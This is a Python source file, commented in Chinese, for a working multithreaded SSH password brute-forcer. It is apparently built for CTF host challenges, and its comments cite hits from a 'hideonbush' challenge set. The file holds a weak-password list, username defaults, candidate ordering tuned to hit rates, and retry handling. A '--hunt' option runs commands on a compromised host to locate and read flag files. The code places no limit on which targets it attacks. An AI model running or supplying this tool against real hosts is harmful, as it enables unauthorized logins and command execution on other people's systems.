#!/usr/bin/env python3
"""ssh 登录爆破器(实战模板沉淀,网络错误回队/超时纪律固化)

用法:
  python3 ssh_brute.py -H 10.0.x.x [-p 22] --mirror                 # 镜像对+同名变体+小表
  python3 ssh_brute.py -H host -p 2222 --users root,admin,devops --passes /REPO/tools/wordlists/corporate_weak.txt -t 8
  python3 ssh_brute.py -H host --users /path/users.txt --passes 'P@ssword,admin123' --hunt

要点(实战教训固化):
- 命中即停:abort 事件清空队列
- 候选按命中概率排序:镜像对(u==u)→ 同名变体(u+123/u@123/u+年份)→ 每用户 TIER1 → 交叉全表
- 网络错误(非认证失败)回队重试(每候选最多 2 次),不再静默跳过——
  限流抖动期曾把真口令跳过导致整轮漏报(实测:镜像轮未中,后台轮 6s 命中)
- 连续 >40 次网络错误判桥断中止;"未命中"结论带网络错误计数,>5% 时警告不可信
- --hunt:命中后自动跑旗猎命令(find /challenge + find flag 文件 + id),省一轮手工
- 默认账号序 `player,user,ops-view,root,admin,ctf`:hideonbush 六题里出旗账号是
  player(003/004/005)与 user(006),而 svc 只是 002 的专属账号;默认喷 root/admin/svc
  等于整轮白打(2026-12-12 一轮 297 条 ssh 命令、0 旗,见 HIDEONBUSH 复盘)
- 依赖 paramiko(pip install paramiko,沙箱重置后需重装)
- 走 perl 桥/端口转发时,-H 填桥地址 -p 填桥端口即可
"""
import argparse
import os
import queue
import sys
import threading
import time

TIER1 = ["", "123456", "password", "P@ssword", "P@ssw0rd", "admin123",
         "Admin@123", "1qaz@WSX", "Aa123456", "root123", "1", "123",
         # hideonbush 实测命中(003 player:sunshine / 004 player:12345 / 006 user:111111)
         "12345", "111111", "sunshine"]
# CTF 主机类题目里出旗账号的样子:player(容器里的普通用户)、user、ops-view(运维);
# root/admin 是真实渗透的默认,但在评测题里常常根本没有这个账号。
DEFAULT_USERS = ["player", "user", "ops-view", "root", "admin", "ctf"]
HUNT_CMD = ("id; hostname; ls -la /challenge/ 2>/dev/null; "
            "cat /challenge/flag*.txt 2>/dev/null; "
            "find / -maxdepth 3 -iname '*flag*' -not -path '/proc/*' -not -path '/sys/*' 2>/dev/null | head -30")


def load_words(spec, default):
    if not spec:
        return list(default)
    import os
    if os.path.exists(spec):  # 文件优先(相对/绝对都认),逗号串兜底
        with open(spec, encoding="utf-8", errors="ignore") as f:
            return [w.strip() for w in f if w.strip()]
    return [w.strip() for w in spec.split(",") if w.strip()]


def build_candidates(users, passes, mirror):
    """镜像对 → 同名变体 → TIER1 → 全表交叉(按命中概率排序)"""
    cands, seen = [], set()

    def add(u, p):
        if p and (u, p) not in seen:
            seen.add((u, p))
            cands.append((u, p))

    if mirror:
        for u in users:
            add(u, u)
            for suf in ("123", "@123", "123456", "@123456", "2023", "2024", "!@#", "888"):
                add(u, u + suf)
                add(u, u.capitalize() + suf)
    for u in users:
        for p in TIER1:
            add(u, p)
    if passes:
        for u in users:
            for p in passes:
                add(u, p)
    return cands


def main() -> int:
    ap = argparse.ArgumentParser(description="ssh 弱口令爆破(命中即停/镜像优先)")
    ap.add_argument("-H", "--host", required=True)
    ap.add_argument("-p", "--port", type=int, default=22)
    ap.add_argument("--users", help="逗号列表或文件路径")
    ap.add_argument("--passes", help="逗号列表或文件路径(缺省=镜像模式)")
    ap.add_argument("--mirror", action="store_true", help="镜像对+同名变体(无 --passes 时默认启用)")
    ap.add_argument("-t", "--threads", type=int, default=6)
    ap.add_argument("--timeout", type=float, default=10.0, help="每连接超时秒")
    ap.add_argument("--hunt", action="store_true", help="命中后自动跑旗猎命令")
    ap.add_argument("--proof", help="把候选/送达/未送达/命中写成 JSON，供 coverproof.py check")
    args = ap.parse_args()

    try:
        import paramiko
    except ImportError:
        print("[!] 缺 paramiko:pip install paramiko"); return 2

    users = load_words(args.users, DEFAULT_USERS) or list(DEFAULT_USERS)
    passes = load_words(args.passes, []) if args.passes else []
    mirror = args.mirror or not passes
    cands = build_candidates(users, passes, mirror)
    print(f"[*] {args.host}:{args.port} users={len(users)} passes={len(passes) or '(mirror)'} "
          f"候选={len(cands)} 线程={args.threads}")

    q = queue.Queue()
    for c in cands:
        q.put(c)
    abort = threading.Event()
    net_err = {"n": 0, "total": 0, "lock": threading.Lock()}
    # 送达率账：delivered=拿到认证应答(成功或拒绝)，undelivered=重试用尽仍未送达
    # hideonbush 实测 004 的 743 组里 243 组从未送达，却被当成"试过了"
    stat = {"delivered": 0, "undelivered": 0}
    retries = {}          # (u,p) -> 已重试次数
    hits = []
    t0 = time.time()

    def worker():
        while not abort.is_set():
            try:
                u, p = q.get_nowait()
            except queue.Empty:
                return
            try:
                cli = paramiko.SSHClient()
                cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                cli.connect(args.host, port=args.port, username=u, password=p,
                            timeout=args.timeout, banner_timeout=args.timeout,
                            auth_timeout=args.timeout,
                            allow_agent=False, look_for_keys=False)
            except paramiko.AuthenticationException:
                with net_err["lock"]:
                    net_err["n"] = 0
                    stat["delivered"] += 1
                continue
            except Exception as e:
                # 网络/桥抖动:回队重试(每候选最多 2 次),不静默跳过
                with net_err["lock"]:
                    net_err["n"] += 1
                    net_err["total"] += 1
                    n = net_err["n"]
                if n == 5:
                    time.sleep(2.0)          # 抖动聚集:退避
                elif n > 40:
                    print(f"[!] 连续网络错误 {n} 次,疑似桥断/目标不可达:{e}")
                    abort.set()
                    return
                k = retries.get((u, p), 0)
                if k < 2:
                    retries[(u, p)] = k + 1
                    q.put((u, p))
                else:
                    with net_err["lock"]:
                        stat["undelivered"] += 1
                continue
            # 命中
            print(f"\n[HIT] {u} : {p}")
            hits.append((u, p))
            if args.hunt:
                try:
                    _, out, err = cli.exec_command(HUNT_CMD, timeout=25)
                    print(out.read().decode(errors="replace")[:3000])
                    e_ = err.read().decode(errors="replace")
                    if e_:
                        print("[stderr]", e_[:300])
                except Exception as e:
                    print("[!] hunt 执行失败:", e)
            cli.close()
            abort.set()
            with q.mutex:
                queue_ = list(q.queue)
                q.queue.clear()
            return

    ths = [threading.Thread(target=worker, daemon=True) for _ in range(max(1, args.threads))]
    for t in ths:
        t.start()
    for t in ths:
        t.join()

    dt = time.time() - t0
    delivered = stat["delivered"]
    # 账要平：候选 = 送达 + 未送达 + 命中（abort 时在飞的候选算未送达）
    undelivered = max(0, len(cands) - delivered - len(hits))
    if args.proof:
        sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
        try:
            from proof import brute_proof, write_proof
        except ImportError:                     # 单独拷走脚本时也不能崩
            brute_proof = write_proof = None  # type: ignore[assignment]
        if brute_proof and write_proof:
            pr = brute_proof(tool="ssh_brute", target=f"{args.host}:{args.port}",
                             candidates=len(cands), delivered=delivered,
                             undelivered=undelivered, hits=hits, elapsed=dt,
                             extra={"users": users, "threads": args.threads})
            if write_proof(args.proof, pr):
                print(f"[+] proof 落盘 {args.proof}：{pr['claim']}")
    if hits:
        print(f"[+] 完成:命中 {len(hits)} 个,耗时 {dt:.0f}s(候选剩余已丢弃,命中即停)")
        return 0
    if (undelivered > len(cands) * 0.05) or (net_err["total"] > len(cands) * 0.05):
        print(f"[!] 警告:未送达 {undelivered} 组 / 网络错误 {net_err['total']} 次"
              f"(>5%),'未命中'结论不可信,建议降并发重跑")
    print(f"[-] 未命中({len(cands)} 候选,送达 {delivered},未送达 {undelivered},{dt:.0f}s)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
